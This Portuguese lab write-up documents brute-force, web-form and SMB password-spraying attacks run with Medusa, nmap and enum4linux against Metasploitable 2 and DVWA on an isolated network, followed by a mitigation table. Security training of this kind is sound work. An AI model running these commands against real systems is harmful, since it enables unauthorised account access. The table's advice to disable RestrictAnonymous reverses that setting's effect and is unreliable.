# 🛡️ Auditoria de Segurança e Simulação de Força Bruta com Kali Linux e Medusa

![Badge Status](https://shields.io)
![Badge Foco](https://shields.io)
![Badge Plataforma](https://shields.io)

## 📋 Sobre o Projeto
Este repositório documenta um estudo técnico e prático sobre **ataques baseados em credenciais** (Brute Force, Password Spraying e Credential Stuffing), desenvolvido como parte do desafio da **DIO (Digital Innovation One)**. 

O objetivo é demonstrar a mecânica de exploração utilizando a ferramenta **Medusa** no **Kali Linux** contra alvos intencionalmente vulneráveis (**Metasploitable 2** e **DVWA**), além de propor controles técnicos e administrativos de mitigação para proteger esses serviços em ambientes corporativos.

---

## 🏗️ Arquitetura do Laboratório
Para garantir o isolamento e a ética nos testes, a topologia do ambiente é estruturada em rede local privada (**Host-Only**):

```text
+-----------------------------------+          +-----------------------------------+

|      Máquina Atacante (Audit)     |          |        Máquina Alvo (Target)      |
|            Kali Linux             |          |          Metasploitable 2         |
|         IP: 192.168.56.101        |          |         IP: 192.168.56.102        |
+-----------------------------------+          +-----------------------------------+

                  |                                              |
                  +---------> Rede Interna (Host-Only) <---------+
                                (Sub-rede 192.168.56.0/24)
```

---

## 🔍 Fase 1: Reconhecimento e Enumeração
Antes de executar testes de autenticação, realiza-se o mapeamento de portas e serviços ativos no alvo utilizando o **Nmap**:

```bash
nmap -sV -p 21,80,139,445 192.168.56.102
```

**Resultados Esperados na Enumeração:**
* **Porta 21/TCP (FTP):** `vsftpd 2.3.4` ativo.
* **Porta 80/TCP (HTTP):** Servidor Apache hospedando a aplicação **DVWA** (*Damn Vulnerable Web Application*).
* **Portas 139 e 445/TCP (SMB):** Serviço Samba ativo para compartilhamento de arquivos.

---

## ⚔️ Fase 2: Cenários de Ataque Simulados

### 1. Ataque de Força Bruta no Serviço FTP
Neste cenário, testamos múltiplas combinações de usuários e senhas contra o serviço FTP utilizando os arquivos contidos na pasta `/wordlists`.

* **Comando utilizado:**
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```
* **Parâmetros:**
  * `-h`: IP do host alvo.
  * `-U` / `-P`: Caminhos para as listas de usuários e senhas.
  * `-M ftp`: Define o módulo do protocolo FTP.
  * `-t 4`: Define 4 conexões simultâneas (threads).
* **Validação de Acesso (Saída Simulada):**
```text
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: msfadmin [SUCCESS]
```

---

### 2. Automação em Formulário Web (DVWA)
Para aplicações web, o Medusa utiliza o módulo `web-form` para enviar requisições HTTP `POST` automatizadas e analisar a resposta do servidor para identificar falhas ou sucessos de login.

* **Comando utilizado:**
```bash
medusa -h 192.168.56.102 -u admin -P wordlists/passwords.txt -M web-form -m FORM:"/dvwa/login.php" -m DENY-SIGNAL:"Login failed" -m FORM-DATA:"post?username=&password=&Login=Login"
```
* **Parâmetros Específicos:**
  * `-m FORM`: Caminho da página de login.
  * `-m DENY-SIGNAL`: Texto exibido na página quando a autenticação falha.
  * `-m FORM-DATA`: Estrutura dos campos enviados na requisição POST.
* **Validação de Acesso (Saída Simulada):**
```text
ACCOUNT FOUND: [web-form] Host: 192.168.56.102 User: admin Password: password [SUCCESS]
```

---

### 3. Enumeração e Password Spraying em SMB
Diferente da força bruta tradicional (que testa várias senhas em um usuário e pode bloquear a conta), o **Password Spraying** testa uma única senha comum contra vários usuários válidos enumerados previamente.

* **Passo A — Enumeração de Usuários (Enum4linux):**
```bash
enum4linux -U 192.168.56.102
```
* **Passo B — Execução do Password Spraying (Medusa):**
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p "123456" -M smbnt
```
* **Parâmetros:**
  * `-p`: Testa uma única senha específica contra toda a lista `-U`.
  * `-M smbnt`: Módulo específico para autenticação SMB/Windows.

---

## 🛡️ Fase 3: Medidas de Mitigação e Hardening
Para remediar as vulnerabilidades exploradas nos cenários acima, aplicam-se controles técnicos em camadas:

| Vetor / Serviço | Vulnerabilidade Explorada | Medidas de Mitigação Recomendadas |
| :--- | :--- | :--- |
| **Geral (Todos)** | Senhas fracas e previsíveis; ausência de controle de tentativas. | Implementar **Política de Senhas Fortes** (mínimo 12 caracteres, complexidade) e **MFA (Autenticação Multifator)**. |
| **FTP (Porta 21)** | Protocolo transmite credenciais em texto claro e permite tentativas ilimitadas. | Substituir o FTP pelo **SFTP** (via SSH) ou FTPS; restringir acesso por firewall/IP e desabilitar login anônimo. |
| **Aplicação Web (DVWA)** | Automação irrestrita de requisições `POST` no formulário de login. | Implementar **Rate Limiting**, bloqueio temporário de conta (*Account Lockout*), **CAPTCHA** após 3 falhas e uso de **WAF** (*Web Application Firewall*). |
| **SMB (Portas 139/445)** | Exposição de lista de usuários via sessões nulas (*Null Sessions*) e senhas padrão. | Desabilitar `RestrictAnonymous` (impedir enumeração anônima), bloquear portas SMB na borda da rede e exigir assinatura SMB (*SMB Signing*). |
| **Monitoramento** | Falta de detecção ativa de varreduras e falhas repetidas de logon. | Configurar ferramentas como **Fail2Ban** (para banir IPs automaticamente após falhas) e centralizar logs em um **SIEM** para alertas em tempo real. |

---

## 📚 Conceitos-Chave Revisados
* **Brute Force:** Tentativa exaustiva de todas as combinações possíveis de caracteres ou dicionários contra um alvo.
* **Password Spraying:** Uso de poucas senhas comuns contra uma grande lista de usuários para evitar bloqueios de conta (*lockout*).
* **Credential Stuffing:** Uso automatizado de pares de e-mail e senha vazados em outros serviços, explorando a reutilização de senhas pelos usuários.
